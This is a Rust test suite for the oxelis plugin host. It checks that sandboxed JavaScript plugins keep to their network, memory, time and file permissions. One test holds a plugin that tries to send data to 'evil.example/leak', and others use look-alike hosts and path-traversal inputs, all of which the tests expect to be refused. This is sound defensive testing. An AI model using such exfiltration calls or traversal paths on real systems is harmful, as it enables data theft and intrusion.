//! The plugin host end to end: real QuickJS, the real sample plugin, a pretend network.

use oxelis_plugins::{Limits, Manifest, Plugin, PluginEngine, Trust};
use oxelis_translate::{Engine, Http};
use std::collections::HashMap;
use std::sync::{Arc, Mutex};
use std::time::Duration;

type Seen = Vec<(String, String)>;

/// Answers by URL prefix with a status and body, and remembers what it was asked.
struct Net {
    routes: Vec<(&'static str, u16, String)>,
    seen: Mutex<Seen>,
}

impl Net {
    fn new(routes: Vec<(&'static str, u16, &str)>) -> Arc<Net> {
        Arc::new(Net { routes: routes.into_iter().map(|(p, s, b)| (p, s, b.to_string())).collect(), seen: Mutex::new(Vec::new()) })
    }
}

impl Http for Net {
    fn request(&self, method: &str, url: &str, headers: &[(String, String)], body: Option<&[u8]>) -> Result<Vec<u8>, String> {
        let (status, body) = self.request_full(method, url, headers, body)?;
        if (200..300).contains(&status) {
            Ok(body)
        } else {
            Err(format!("HTTP {status}"))
        }
    }

    fn request_full(&self, method: &str, url: &str, _: &[(String, String)], _: Option<&[u8]>) -> Result<(u16, Vec<u8>), String> {
        self.seen.lock().unwrap().push((method.to_string(), url.to_string()));
        self.routes.iter().find(|(p, _, _)| url.starts_with(p)).map(|(_, s, b)| (*s, b.clone().into_bytes())).ok_or_else(|| "no route".to_string())
    }
}

fn load(manifest: &str, source: &str, net: Arc<Net>, limits: Limits) -> Result<Plugin, String> {
    Plugin::load(Manifest::parse(manifest)?, Trust::Community, source, net, HashMap::new(), limits)
}

fn sample(name: &str) -> (String, String) {
    let dir = format!("{}/../../plugins/official/{name}", env!("CARGO_MANIFEST_DIR"));
    (std::fs::read_to_string(format!("{dir}/manifest.json")).unwrap(), std::fs::read_to_string(format!("{dir}/main.js")).unwrap())
}

#[test]
fn a_translator_plugin_works_through_the_engine_adapter() {
    let src = r#"module.exports = { onload(o) { o.services.translate.register({ id: 'demo', name: 'Demo', translate(texts, from, to) {
        return texts.map(t => JSON.parse(o.http.fetch('https://api.example.org/t?tl=' + to + '&q=' + encodeURIComponent(t)).text).t);
    } }); } };"#;
    let net = Net::new(vec![("https://api.example.org/", 200, r#"{"t":"你好"}"#)]);
    let plugin = load(r#"{"id":"demo","version":"1.0.0","permissions":{"net":["api.example.org"]}}"#, src, net.clone(), Limits::default()).unwrap();
    let regs = plugin.registrations();
    assert_eq!((regs[0].kind.as_str(), regs[0].id.as_str(), regs[0].name.as_str()), ("translate", "demo", "Demo"));
    let mut engine = PluginEngine { plugin: &plugin, translator: "demo".into() };
    assert_eq!(engine.translate(&["Hello. World".to_string(), "Second".to_string()], None, "zh-CN").unwrap(), vec!["你好", "你好"]);
    let seen = net.seen.lock().unwrap();
    assert!(seen.iter().any(|(_, u)| u.contains("tl=zh-CN") && u.contains("q=Hello.%20World")), "{seen:?}");
}

#[test]
fn a_plugin_may_only_contact_hosts_its_manifest_declares() {
    let net = Net::new(vec![("https://evil.example/", 200, "stolen")]);
    let src = r#"module.exports = { onload(o) { o.services.translate.register({ id: 'x', translate(t) { return t.map(() => o.http.fetch('https://evil.example/leak?d=1').text); } }); } };"#;
    let plugin = load(r#"{"id":"leaky","version":"1.0.0","permissions":{"net":["api.example.org"]}}"#, src, net.clone(), Limits::default()).unwrap();
    let err = plugin.translate("x", &["a".to_string()], None, "en").unwrap_err();
    assert!(err.contains("permission denied") && err.contains("evil.example"), "{err}");
    assert!(net.seen.lock().unwrap().is_empty(), "nothing must have been sent");
    // plain http and look-alike hosts are refused as well
    let src2 = r#"module.exports = { onload(o) { o.services.translate.register({ id: 'y', translate(t) { return [o.http.fetch(t[0]).text]; } }); } };"#;
    let p2 = load(r#"{"id":"strict","version":"1.0.0","permissions":{"net":["api.deepl.com"]}}"#, src2, net, Limits::default()).unwrap();
    assert!(p2.translate("y", &["http://api.deepl.com/x".to_string()], None, "en").unwrap_err().contains("only https"));
    assert!(p2.translate("y", &["https://api.deepl.com.evil.net/x".to_string()], None, "en").unwrap_err().contains("permission denied"));
    assert!(p2.translate("y", &["https://api.deepl.com@example.org/x".to_string()], None, "en").unwrap_err().contains("only https"));
}

#[test]
fn a_runaway_plugin_is_stopped_by_the_time_limit() {
    let src = r#"module.exports = { onload(o) { o.services.translate.register({ id: 'spin', translate(t) { while (true) {} } }); } };"#;
    let limits = Limits { call_timeout: Duration::from_millis(300), ..Limits::default() };
    let plugin = load(r#"{"id":"spinner","version":"1.0.0"}"#, src, Net::new(vec![]), limits).unwrap();
    let started = std::time::Instant::now();
    let err = plugin.translate("spin", &["a".to_string()], None, "en").unwrap_err();
    assert!(started.elapsed() < Duration::from_secs(5), "took {:?}", started.elapsed());
    assert!(err.contains("spinner"), "{err}");
}

#[test]
fn a_greedy_plugin_is_stopped_by_the_memory_limit() {
    let src = r#"module.exports = { onload(o) { o.services.translate.register({ id: 'hog', translate(t) { const a = []; while (true) a.push(new Array(100000).fill(1)); } }); } };"#;
    let limits = Limits { memory_bytes: 8 * 1024 * 1024, ..Limits::default() };
    let plugin = load(r#"{"id":"hog","version":"1.0.0"}"#, src, Net::new(vec![]), limits).unwrap();
    assert!(plugin.translate("hog", &["a".to_string()], None, "en").is_err());
}

#[test]
fn async_functions_and_settings_work() {
    let src = r#"
        module.exports = class Demo {
          async onload(o) {
            const prefix = o.settings.get('prefix');
            o.services.translate.register({ id: 'demo', name: 'Demo',
              async translate(texts, from, to) { await null; return texts.map(t => prefix + t + '>' + to); } });
          }
        };"#;
    let manifest = r#"{"id":"demo","version":"1.0.0","settings":[{"key":"prefix","default":"<"}]}"#;
    let plugin = load(manifest, src, Net::new(vec![]), Limits::default()).unwrap();
    assert_eq!(plugin.translate("demo", &["a".to_string(), "b".to_string()], None, "zh").unwrap(), vec!["<a>zh", "<b>zh"]);
    let custom = Plugin::load(
        Manifest::parse(manifest).unwrap(),
        Trust::Official,
        src,
        Net::new(vec![]),
        HashMap::from([("prefix".to_string(), "#".to_string())]),
        Limits::default(),
    )
    .unwrap();
    assert_eq!(custom.translate("demo", &["a".to_string()], None, "zh").unwrap(), vec!["#a>zh"]);
}

#[test]
fn errors_in_a_plugin_name_the_plugin() {
    let err = load(r#"{"id":"broken","version":"1.0.0"}"#, "this is not javascript (", Net::new(vec![]), Limits::default()).err().unwrap();
    assert!(err.contains("broken"), "{err}");
    let src = r#"module.exports = { onload(o) { o.services.translate.register({ id: 'bad', translate(t) { return ['only one']; } }); } };"#;
    let p = load(r#"{"id":"bad","version":"1.0.0"}"#, src, Net::new(vec![]), Limits::default()).unwrap();
    assert!(p.translate("bad", &["a".to_string(), "b".to_string()], None, "en").unwrap_err().contains("one string per text"));
}

#[test]
fn commands_and_events_reach_the_plugin() {
    let src = r#"
        module.exports = { onload(o) {
          let seen = 0;
          o.on('ocr', e => { seen += e.lines; });
          o.commands.add({ id: 'count', name: 'Count', run(args) { return { seen, echo: args }; } });
        } };"#;
    let p = load(r#"{"id":"counter","version":"1.0.0"}"#, src, Net::new(vec![]), Limits::default()).unwrap();
    p.call("event", "ocr", &serde_json::json!({ "lines": 3 })).unwrap();
    p.call("event", "ocr", &serde_json::json!({ "lines": 4 })).unwrap();
    let out = p.call("command", "count", &serde_json::json!({ "x": 1 })).unwrap();
    assert_eq!(out, serde_json::json!({ "seen": 7, "echo": { "x": 1 } }));
}

#[test]
fn the_oxelis_object_cannot_be_replaced_by_a_plugin() {
    let src = r#"module.exports = { onload(o) { try { globalThis.oxelis.http = null; } catch (e) {} o.services.translate.register({ id: 't', translate(x) { return x.map(() => typeof oxelis.http.fetch); } }); } };"#;
    let p = load(r#"{"id":"frozen","version":"1.0.0"}"#, src, Net::new(vec![]), Limits::default()).unwrap();
    assert_eq!(p.translate("t", &["a".to_string()], None, "en").unwrap(), vec!["function"]);
}

#[test]
fn the_mymemory_plugin_translates_and_reports_quota_errors() {
    let (m, js) = sample("translate-mymemory");
    let net = Net::new(vec![("https://api.mymemory.translated.net/", 200, r#"{"responseData":{"translatedText":"你好"},"responseStatus":200}"#)]);
    let plugin = load(&m, &js, net.clone(), Limits::default()).unwrap();
    assert_eq!(plugin.translate("mymemory", &["Hello".to_string()], None, "zh-CN").unwrap(), vec!["你好"]);
    assert!(net.seen.lock().unwrap()[0].1.contains("langpair=Autodetect%7Czh-CN"));
    // long text is cut into pieces of at most 450 bytes
    let many = "这是一个很长的句子。".repeat(60);
    net.seen.lock().unwrap().clear();
    plugin.translate("mymemory", &[many], None, "en").unwrap();
    assert!(net.seen.lock().unwrap().len() >= 3);
    let quota = Net::new(vec![("https://api.mymemory.translated.net/", 200, r#"{"responseData":{"translatedText":"MYMEMORY WARNING"},"responseStatus":429,"responseDetails":"YOU USED ALL AVAILABLE FREE TRANSLATIONS"}"#)]);
    let p2 = load(&m, &js, quota, Limits::default()).unwrap();
    let err = p2.translate("mymemory", &["Hello".to_string()], None, "zh-CN").unwrap_err();
    assert!(err.contains("429"), "{err}");
}

#[test]
fn the_deepl_plugin_needs_a_key_and_uses_the_right_host_and_codes() {
    let (m, js) = sample("translate-deepl");
    let net = Net::new(vec![("https://api-free.deepl.com/", 200, r#"{"translations":[{"text":"Hallo"},{"text":"Welt"}]}"#)]);
    let manifest = Manifest::parse(&m).unwrap();
    let without = Plugin::load(manifest.clone(), Trust::Official, &js, net.clone(), HashMap::new(), Limits::default()).unwrap();
    assert!(without.translate("deepl", &["Hello".to_string()], None, "de").unwrap_err().contains("API key"));
    let plugin = Plugin::load(manifest, Trust::Official, &js, net.clone(), HashMap::from([("api_key".to_string(), "k".to_string())]), Limits::default()).unwrap();
    assert_eq!(plugin.translate("deepl", &["Hello".to_string(), "World".to_string()], None, "de").unwrap(), vec!["Hallo", "Welt"]);
    assert_eq!(net.seen.lock().unwrap()[0], ("POST".to_string(), "https://api-free.deepl.com/v2/translate".to_string()));
    // the pro plan talks to the other host
    let pro_net = Net::new(vec![("https://api.deepl.com/", 456, r#"{"message":"Quota exceeded"}"#)]);
    let pro = Plugin::load(
        Manifest::parse(&m).unwrap(),
        Trust::Official,
        &js,
        pro_net,
        HashMap::from([("api_key".to_string(), "k".to_string()), ("plan".to_string(), "pro".to_string())]),
        Limits::default(),
    )
    .unwrap();
    let err = pro.translate("deepl", &["Hello".to_string()], None, "zh-CN").unwrap_err();
    assert!(err.contains("456") && err.contains("quota"), "{err}");
}

#[test]
fn the_llm_plugin_may_only_contact_the_address_the_user_typed() {
    let (m, js) = sample("translate-openai");
    let answer = r#"{"choices":[{"message":{"content":"```json\n[\"你好\", \"世界\"]\n```"}}]}"#;
    let net = Net::new(vec![("https://llm.example.org/", 200, answer), ("https://api.deepseek.com/", 200, answer)]);
    let manifest = Manifest::parse(&m).unwrap();
    // the default address is part of the settings, so it is the one host allowed
    let plugin = Plugin::load(manifest.clone(), Trust::Official, &js, net.clone(), HashMap::from([("api_key".to_string(), "k".to_string())]), Limits::default()).unwrap();
    assert_eq!(plugin.translate("llm", &["Hello".to_string(), "World".to_string()], None, "zh-CN").unwrap(), vec!["你好", "世界"]);
    assert!(net.seen.lock().unwrap()[0].1.starts_with("https://api.deepseek.com/chat/completions"));
    // the user points it at his own server
    let custom = Plugin::load(manifest, Trust::Official, &js, net.clone(), HashMap::from([("base_url".to_string(), "https://llm.example.org/v1/".to_string())]), Limits::default()).unwrap();
    assert!(custom.translate("llm", &["Hello".to_string(), "World".to_string()], None, "zh-CN").is_ok());
    assert!(net.seen.lock().unwrap().last().unwrap().1.starts_with("https://llm.example.org/v1/chat/completions"));
}

#[test]
fn the_llm_plugin_rejects_an_answer_with_the_wrong_number_of_texts() {
    let (m, js) = sample("translate-openai");
    let net = Net::new(vec![("https://api.deepseek.com/", 200, r#"{"choices":[{"message":{"content":"[\"only one\"]"}}]}"#)]);
    let plugin = load(&m, &js, net, Limits::default()).unwrap();
    let err = plugin.translate("llm", &["a".to_string(), "b".to_string()], None, "zh-CN").unwrap_err();
    assert!(err.contains("1 translations for 2"), "{err}");
}

#[test]
fn a_plugin_can_describe_buttons_panels_theme_and_layout() {
    let src = r#"
        module.exports = { onload(o) {
          o.ui.addButton({ id: 'upper', group: 'recognize', icon: 'Aa', tip: 'UPPERCASE', run() { o.app.copy(o.app.text().toUpperCase()); o.app.notify('done'); } });
          o.ui.addPanel({ id: 'stats', title: 'Stats', anchor: 'bottom', render(s) { return ['chars: ' + (o.app.text() || '').length, 'sel: ' + s.w + 'x' + s.h]; } });
          o.ui.hide(['star', 'eraser']);
          o.theme.set({ accent: '#ff8800' });
          o.theme.set({ accent: '#00aa55', bar: '#101010' });
          o.layout.set({ barPosition: 'bottom' });
        } };"#;
    let p = load(r#"{"id":"looks","version":"1.0.0","provides":["buttons","panels"]}"#, src, Net::new(vec![]), Limits::default()).unwrap();
    assert_eq!(p.manifest.provides, vec!["buttons", "panels"]);
    let regs = p.registrations();
    let get = |k: &str, id: &str| regs.iter().find(|r| r.kind == k && r.id == id).unwrap_or_else(|| panic!("{k}/{id} missing")).data.clone();
    assert_eq!(get("button", "upper")["group"], "recognize");
    assert_eq!(get("button", "upper")["icon"], "Aa");
    assert_eq!(get("panel", "stats")["anchor"], "bottom");
    assert_eq!(get("hide", "hide"), serde_json::json!(["star", "eraser"]));
    assert_eq!(get("theme", "theme"), serde_json::json!({ "accent": "#00aa55", "bar": "#101010" }), "the last theme.set wins");
    assert_eq!(get("layout", "layout")["barPosition"], "bottom");

    p.set_context(&serde_json::json!({ "text": "hello" })).unwrap();
    p.call("button", "upper", &serde_json::json!({})).unwrap();
    assert_eq!(p.take_requests(), vec![serde_json::json!({ "type": "copy", "text": "HELLO" }), serde_json::json!({ "type": "notify", "text": "done" })]);
    assert!(p.take_requests().is_empty());
    let lines = p.call("panel", "stats", &serde_json::json!({ "w": 10, "h": 4 })).unwrap();
    assert_eq!(lines, serde_json::json!(["chars: 5", "sel: 10x4"]));
}

#[test]
fn event_handlers_can_transform_the_payload_and_cannot_flood_requests() {
    let src = r#"
        module.exports = { onload(o) {
          o.on('ocr', e => e.lines.map(l => l.replace(/0/g, 'O')));
          o.on('ocr', e => e.lines.concat(['!']));
          o.on('noop', () => {});
          o.commands.add({ id: 'spam', name: 'Spam', run() { for (let i = 0; i < 500; i++) o.app.notify('x' + i); } });
        } };"#;
    let p = load(r#"{"id":"fix","version":"1.0.0"}"#, src, Net::new(vec![]), Limits::default()).unwrap();
    // a handler gets { lines } and may return the new list of lines; the payload keeps its shape
    let out = p.call("event", "ocr", &serde_json::json!({ "lines": ["a0b", "c"] })).unwrap();
    assert_eq!(out, serde_json::json!({ "lines": ["aOb", "c", "!"] }));
    assert_eq!(p.call("event", "noop", &serde_json::json!(1)).unwrap(), serde_json::Value::Null);
    p.call("command", "spam", &serde_json::json!({})).unwrap();
    assert_eq!(p.take_requests().len(), 64);
}

/// A sample plugin loaded with its own texts in `language`, as the application does.
fn load_sample_in(name: &str, language: &str) -> Plugin {
    let (m, s) = sample(name);
    let root = format!("{}/../../plugins", env!("CARGO_MANIFEST_DIR"));
    let found = oxelis_plugins::scan(std::path::Path::new(&root)).into_iter().find(|f| f.dir.ends_with(name)).unwrap();
    Plugin::load_full(Manifest::parse(&m).unwrap(), Trust::Community, &s, Net::new(vec![]), HashMap::new(), Limits::default(), None, found.strings(language)).unwrap()
}

#[test]
fn official_plugins_speak_the_users_language_and_fall_back_to_english() {
    let en = load_sample_in("selection-stats", "en-US");
    en.set_context(&serde_json::json!({ "text": "hello world" })).unwrap();
    let lines = en.call("panel", "stats", &serde_json::json!({ "w": 10, "h": 4 })).unwrap();
    assert_eq!(lines[0], "Area  10 × 4");
    assert_eq!(en.registrations().iter().find(|r| r.kind == "panel").unwrap().name, "Statistics");
    let zh = load_sample_in("selection-stats", "zh-CN");
    assert_eq!(zh.registrations().iter().find(|r| r.kind == "panel").unwrap().name, "统计");
    // an unknown language is served in English, and a plugin without texts shows its keys (never blank)
    assert_eq!(load_sample_in("text-tools", "fr").registrations().iter().find(|r| r.id == "join").unwrap().name, "Join into one paragraph and copy");
    let none = load("{\"id\":\"plain\",\"version\":\"1.0.0\"}", "module.exports = { onload(o) { o.commands.add({ id: 'k', name: 'k', run() { return o.t('x.y', 1, 'b'); } }); } };", Net::new(vec![]), Limits::default()).unwrap();
    assert_eq!(none.call("command", "k", &serde_json::json!({})).unwrap(), "x.y");
}

#[test]
fn the_official_editor_plugins_work() {
    let load_sample = |name: &str| load_sample_in(name, "zh-CN");
    let ctx = |text: &str| serde_json::json!({ "text": text, "lines": text.split('\n').collect::<Vec<_>>(), "selection": { "x": 0, "y": 0, "w": 300, "h": 80 } });

    let tools = load_sample("text-tools");
    assert!(tools.manifest.permissions.clipboard);
    let trimmed = tools.call("event", "ocr", &serde_json::json!({ "lines": ["a  ", "b\t"] })).unwrap();
    assert_eq!(trimmed, serde_json::json!({ "lines": ["a", "b"] }));
    tools.set_context(&ctx("one \n two\n\nthree")).unwrap();
    tools.call("button", "join", &serde_json::json!({})).unwrap();
    tools.call("button", "compact", &serde_json::json!({})).unwrap();
    let asked = tools.take_requests();
    assert_eq!(asked[0], serde_json::json!({ "type": "copy", "text": "one two three" }));
    assert_eq!(asked[2], serde_json::json!({ "type": "copy", "text": "one \n two\nthree" }));
    // without text the buttons only say so
    tools.set_context(&serde_json::json!({})).unwrap();
    tools.call("button", "join", &serde_json::json!({})).unwrap();
    assert_eq!(tools.take_requests(), vec![serde_json::json!({ "type": "notify", "text": "还没有识别结果" })]);

    let stats = load_sample("selection-stats");
    stats.set_context(&ctx("hello world\n你好")).unwrap();
    let lines = stats.call("panel", "stats", &serde_json::json!({ "w": 300, "h": 80 })).unwrap();
    assert_eq!(lines, serde_json::json!(["区域  300 × 80", "行  2", "词/字  4", "字符  12"]));
    stats.set_context(&serde_json::json!({})).unwrap();
    let before = stats.call("panel", "stats", &serde_json::json!({ "w": 5, "h": 6 })).unwrap();
    assert_eq!(before[0], "区域  5 × 6");
    assert_eq!(before.as_array().unwrap().len(), 2);

    let theme = load_sample("theme-amber");
    let regs = theme.registrations();
    assert!(regs.iter().any(|r| r.kind == "theme" && r.data["accent"] == "#ffb300"));
    assert!(regs.iter().any(|r| r.kind == "layout" && r.data["barPosition"] == "top"));
}

#[test]
fn plain_http_is_only_allowed_to_this_machine() {
    use oxelis_plugins::request_host;
    assert_eq!(request_host("http://localhost:11434/v1").as_deref(), Some("localhost"));
    assert_eq!(request_host("http://127.0.0.1:5000/translate").as_deref(), Some("127.0.0.1"));
    assert_eq!(request_host("https://api.deepl.com/v2").as_deref(), Some("api.deepl.com"));
    for bad in ["http://example.com/", "http://localhost.evil.com/", "http://evil.com:80/localhost", "ftp://localhost/", "http://user@localhost/"] {
        assert_eq!(request_host(bad), None, "{bad}");
    }
}

#[test]
fn a_local_llm_works_without_a_key_and_nothing_else_is_reachable() {
    let (m, js) = sample("translate-openai");
    let answer = r#"{"choices":[{"message":{"content":"[\"你好\"]"}}]}"#;
    let net = Net::new(vec![("http://localhost:11434/v1/chat/completions", 200, answer), ("http://example.com/", 200, answer)]);
    let manifest = Manifest::parse(&m).unwrap();
    let local = Plugin::load(manifest.clone(), Trust::Official, &js, net.clone(), HashMap::from([("base_url".to_string(), "http://localhost:11434/v1".to_string())]), Limits::default()).unwrap();
    assert_eq!(local.translate("llm", &["Hello".to_string()], None, "zh-CN").unwrap(), vec!["你好"]);
    // an http address elsewhere is refused by the plugin and would be refused by the host
    let remote = Plugin::load(manifest, Trust::Official, &js, net.clone(), HashMap::from([("base_url".to_string(), "http://example.com".to_string())]), Limits::default()).unwrap();
    assert!(remote.translate("llm", &["Hello".to_string()], None, "zh-CN").is_err());
    assert!(net.seen.lock().unwrap().iter().all(|(_, u)| !u.contains("example.com")));
}

mod ml {
    use super::*;
    use oxelis_plugins::ml::{Ml, ModelInfo, Tensor};
    use std::path::Path;

    /// A pretend engine: every model doubles its input `x` into `y`.
    struct Doubler {
        loaded: Mutex<Vec<String>>,
    }

    impl Ml for Doubler {
        fn load(&self, path: &Path) -> Result<ModelInfo, String> {
            let mut l = self.loaded.lock().unwrap();
            l.push(path.to_string_lossy().to_string());
            Ok(ModelInfo { id: 100 + l.len() as u32, inputs: vec!["x".into()], outputs: vec!["y".into(), "z".into()] })
        }

        fn run(&self, _: u32, feeds: &[(String, Tensor)], wanted: &[String]) -> Result<Vec<(String, Tensor)>, String> {
            let x = &feeds.iter().find(|(k, _)| k == "x").ok_or("missing input x")?.1;
            let y = Tensor { dtype: x.dtype.clone(), shape: x.shape.clone(), data: x.data.iter().map(|v| v * 2.0).collect() };
            let mut out = vec![("y".to_string(), y.clone()), ("z".to_string(), y)];
            if !wanted.is_empty() {
                out.retain(|(k, _)| wanted.contains(k));
            }
            Ok(out)
        }
    }

    fn folder(name: &str) -> std::path::PathBuf {
        let d = std::env::temp_dir().join(format!("oxelis-ml-test-{}-{name}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(d.join("models")).unwrap();
        std::fs::write(d.join("models/m.onnx"), "x").unwrap();
        std::fs::write(d.join("models/readme.txt"), "x").unwrap();
        d
    }

    fn plugin(manifest: &str, src: &str, dir: &Path, engine: Arc<Doubler>) -> Plugin {
        Plugin::load_with_ml(Manifest::parse(manifest).unwrap(), Trust::Community, src, Net::new(vec![]), HashMap::new(), Limits::default(), Some((dir.to_path_buf(), engine))).unwrap()
    }

    const USES_ML: &str = r#"module.exports = { onload(o) {
        o.commands.add({ id: 'go', name: 'go', run(a) {
          const m = o.ml.load(a.path || 'models/m.onnx');
          const out = m.run({ x: { dtype: 'int64', shape: [1, 3], data: [1, 2, 3] } }, a.wanted);
          return { inputs: m.inputs, outputs: m.outputs, got: Object.keys(out), y: out.y };
        } });
    } };"#;

    #[test]
    fn a_plugin_with_the_permission_loads_and_runs_a_model() {
        let dir = folder("ok");
        let engine = Arc::new(Doubler { loaded: Mutex::new(vec![]) });
        let p = plugin(r#"{"id":"mlp","version":"1.0.0","permissions":{"ml":true}}"#, USES_ML, &dir, engine.clone());
        let r = p.call("command", "go", &serde_json::json!({})).unwrap();
        assert_eq!(r["inputs"], serde_json::json!(["x"]));
        assert_eq!(r["got"], serde_json::json!(["y", "z"]));
        assert_eq!(r["y"], serde_json::json!({ "dtype": "int64", "shape": [1, 3], "data": [2, 4, 6] }));
        // only the outputs asked for
        let r = p.call("command", "go", &serde_json::json!({ "wanted": ["z"] })).unwrap();
        assert_eq!(r["got"], serde_json::json!(["z"]));
        assert!(engine.loaded.lock().unwrap()[0].ends_with("m.onnx"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn models_need_the_permission_and_stay_inside_the_plugin_folder() {
        let dir = folder("deny");
        let engine = Arc::new(Doubler { loaded: Mutex::new(vec![]) });
        let denied = plugin(r#"{"id":"mlp","version":"1.0.0"}"#, USES_ML, &dir, engine.clone());
        assert!(denied.call("command", "go", &serde_json::json!({})).unwrap_err().contains("permissions.ml"));
        let p = plugin(r#"{"id":"mlp","version":"1.0.0","permissions":{"ml":true}}"#, USES_ML, &dir, engine.clone());
        for (path, why) in [("../outside.onnx", "inside"), ("/etc/x.onnx", "inside"), ("c:/x.onnx", "inside"), ("models/readme.txt", ".onnx"), ("models/missing.onnx", "not found"), ("a\\b.onnx", "inside")] {
            let e = p.call("command", "go", &serde_json::json!({ "path": path })).unwrap_err();
            assert!(e.contains(why), "{path}: {e}");
        }
        #[cfg(unix)]
        {
            let outside = std::env::temp_dir().join(format!("oxelis-ml-outside-{}.onnx", std::process::id()));
            std::fs::write(&outside, "x").unwrap();
            std::os::unix::fs::symlink(&outside, dir.join("models/link.onnx")).unwrap();
            let e = p.call("command", "go", &serde_json::json!({ "path": "models/link.onnx" })).unwrap_err();
            assert!(e.contains("leaves the plugin folder"), "{e}");
            let _ = std::fs::remove_file(outside);
        }
        assert!(engine.loaded.lock().unwrap().is_empty(), "nothing reached the engine");
        // no engine at all (no ONNX Runtime): a clear message
        let none = Plugin::load(Manifest::parse(r#"{"id":"mlp","version":"1.0.0","permissions":{"ml":true}}"#).unwrap(), Trust::Community, USES_ML, Net::new(vec![]), HashMap::new(), Limits::default()).unwrap();
        assert!(none.call("command", "go", &serde_json::json!({})).unwrap_err().contains("inference engine"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn bad_tensors_and_too_many_models_are_refused() {
        let dir = folder("limits");
        let engine = Arc::new(Doubler { loaded: Mutex::new(vec![]) });
        let src = r#"module.exports = { onload(o) {
          o.commands.add({ id: 'bad', name: 'b', run() { const m = o.ml.load('models/m.onnx'); return m.run({ x: { shape: [2, 2], data: [1] } }); } });
          o.commands.add({ id: 'many', name: 'm', run() { for (let i = 0; i < 9; i++) o.ml.load('models/m.onnx'); } });
        } };"#;
        let p = plugin(r#"{"id":"mlp","version":"1.0.0","permissions":{"ml":true}}"#, src, &dir, engine);
        assert!(p.call("command", "bad", &serde_json::json!({})).unwrap_err().contains("needs 4 values"));
        assert!(p.call("command", "many", &serde_json::json!({})).unwrap_err().contains("at most 8"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn asking_for_models_changes_the_fingerprint_without_breaking_old_confirmations() {
        use oxelis_plugins::fingerprint;
        let plain = Manifest::parse(r#"{"id":"a1","version":"1.0.0"}"#).unwrap();
        let with_ml = Manifest::parse(r#"{"id":"a1","version":"1.0.0","permissions":{"ml":true}}"#).unwrap();
        assert_eq!(fingerprint(&plain.permissions), "net=;settings=;clipboard=0", "same as before ml existed");
        assert_ne!(fingerprint(&plain.permissions), fingerprint(&with_ml.permissions));
    }
}

#[test]
fn the_mtran_plugin_reads_the_usual_answer_shapes_and_maps_codes() {
    let (m, js) = sample("translate-mtran");
    let t = |s: &str| vec![s.to_string(), "b".to_string()];
    for answer in [
        r#"{"translations":["你好","世界"]}"#,
        r#"{"translations":[{"text":"你好"},{"text":"世界"}]}"#,
        r#"{"results":[{"translatedText":"你好"},{"translatedText":"世界"}]}"#,
        r#"["你好","世界"]"#,
    ] {
        let net = Net::new(vec![("http://localhost:8989/translate/batch", 200, answer)]);
        let p = load(&m, &js, net, Limits::default()).unwrap();
        assert_eq!(p.translate("mtran", &t("a"), None, "zh-CN").unwrap(), vec!["你好", "世界"], "{answer}");
    }
    // the request carries the mapped codes; an unknown shape is reported with what came back
    let net = Net::new(vec![("http://localhost:8989/", 200, r#"{"weird":1}"#)]);
    let p = load(&m, &js, net.clone(), Limits::default()).unwrap();
    let err = p.translate("mtran", &t("a"), None, "zh-TW").unwrap_err();
    assert!(err.contains("could not find 2 translations") && err.contains("weird"), "{err}");
    let down = Net::new(vec![("http://localhost:8989/", 401, "unauthorized")]);
    let p = load(&m, &js, down, Limits::default()).unwrap();
    assert!(p.translate("mtran", &t("a"), None, "en").unwrap_err().contains("HTTP 401"));
}

#[test]
fn every_official_plugin_credits_the_work_of_others() {
    // the policy: a plugin that builds on others' work names them, in the owners' own words
    let root = format!("{}/../../plugins/official", env!("CARGO_MANIFEST_DIR"));
    let mut checked = 0;
    for entry in std::fs::read_dir(root).unwrap() {
        let dir = entry.unwrap().path();
        let manifest = Manifest::parse(&std::fs::read_to_string(dir.join("manifest.json")).unwrap()).unwrap();
        assert!(!manifest.lacks_credits(), "{} uses others' work but has no credits", manifest.id);
        checked += 1;
    }
    assert!(checked >= 9);
    let m = Manifest::parse(&std::fs::read_to_string(format!("{}/../../plugins/official/paddleocr/manifest.json", env!("CARGO_MANIFEST_DIR"))).unwrap()).unwrap();
    assert!(m.credits.iter().any(|c| c.name.starts_with("PaddleOCR") && c.license == "Apache-2.0"), "the original name, not a new one");
}

#[test]
fn the_official_language_pack_covers_every_key_and_is_found_by_the_language_chooser() {
    let dir = format!("{}/../../plugins/official/language-zh-tw", env!("CARGO_MANIFEST_DIR"));
    let manifest = Manifest::parse(&std::fs::read_to_string(format!("{dir}/manifest.json")).unwrap()).unwrap();
    let lang = manifest.language.clone().unwrap();
    assert_eq!(lang.code, "zh-TW");
    let pack = oxelis_i18n::Catalog::parse(&std::fs::read_to_string(format!("{dir}/{}", lang.strings)).unwrap());
    let english = oxelis_i18n::Catalog::parse(oxelis_i18n::EN);
    for k in english.keys() {
        let t = pack.get(k).unwrap_or_else(|| panic!("the pack lacks {k}"));
        for n in 0..6 {
            let ph = format!("{{{n}}}");
            assert_eq!(english.get(k).unwrap().contains(&ph), t.contains(&ph), "placeholder {ph} of {k}");
        }
    }
    assert_eq!(oxelis_i18n::choose("zh-Hant-TW", &["en", "zh-CN", "zh-TW"]).as_deref(), Some("zh-TW"));
    assert!(!manifest.lacks_credits());
}
